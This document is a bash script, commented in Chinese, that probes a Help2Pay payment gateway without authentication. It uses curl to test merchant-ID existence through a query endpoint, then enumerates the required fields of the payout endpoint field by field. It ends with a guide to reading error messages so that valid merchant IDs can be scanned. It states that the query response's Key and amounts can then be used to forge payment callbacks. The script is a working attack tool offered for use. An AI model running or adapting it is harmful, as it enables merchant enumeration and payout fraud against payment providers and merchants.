#!/usr/bin/env bash
# Help2Pay 网关：商户号存在性 oracle + 出款契约枚举 + IP 白名单闸门确认
# 用法: ./help2pay_query_payout_unauth.sh [merchantId] [reference]
#   真命中白名单后再把 ① 的响应吃下来，Key 即回调签名摘要
set -u
M="${1:-INT1353}"
REF="${2:-$(date -u +%Y%m%d%H%M%S)ARTEX}"
Q="https://query.testingzone88.com"
A="https://app.testingzone88.com"
CURL=(curl -sS --noproxy '*' -m 15 -w '\n[http %{http_code} %{content_type}]\n')

echo "== ① 查询接口：存在性 + 闸门 =="
# 必须 -d '' 才会带 Content-Length，否则 IIS 411
echo "-- 真实/待测商户 $M"
"${CURL[@]}" -X POST -d '' "$Q/Services/Merchants/$M/TransferStatus/$REF"
echo "-- 负控：不存在的商户 INT9999（应回 Invalid Merchant）"
"${CURL[@]}" -X POST -d '' "$Q/Services/Merchants/INT9999/TransferStatus/$REF"

echo
echo "== ② 出款接口：逐字段契约枚举（故意只给 Key）=="
"${CURL[@]}" -X POST "$A/MerchantPayout/$M" -d 'Key=<REDACTED>'

echo
echo "== ③ 全字段 + 正确 datetime 格式 =="
BODY="Key=<REDACTED>"
BODY="$BODY&ClientIP=1.1.1.1"
BODY="$BODY&ReturnURI=https://example.com/cb"
BODY="$BODY&MerchantCode=$M"
BODY="$BODY&Amount=100"
BODY="$BODY&CurrencyCode=THB"
BODY="$BODY&TransactionID=artex1"
BODY="$BODY&MemberCode=artexm"
BODY="$BODY&toBankAccountName=ARTEX"
BODY="$BODY&toBankAccountNumber=0000000000"
BODY="$BODY&BankCode=KTB"
BODY="$BODY&TransactionDateTime=$(date -u '+%Y-%m-%d %I:%M:%S%p')"
"${CURL[@]}" -X POST "$A/MerchantPayout/$M" -d "$BODY"

echo
echo "判据:"
echo "  Invalid Merchant        -> 商户号不存在（换号扫）"
echo "  Invalid IP Address      -> 号存在、接口可达、契约未展开（query 侧只此一闸）"
echo "  <X> is required         -> 按回显名继续补字段（顺序见脚本 ③）"
echo "  Invalid Datetime format -> 改 'YYYY-MM-DD hh:mm:ssAM|PM'"
echo "  Invalid IP Address>>>IP -> 契约完整，唯一卡点=白名单(IP 即你的真实出口)"
echo "命中白名单后重放 ① 并解析 XML: Amount/Currency/CustomerID/Key 可直接用于伪造支付回调"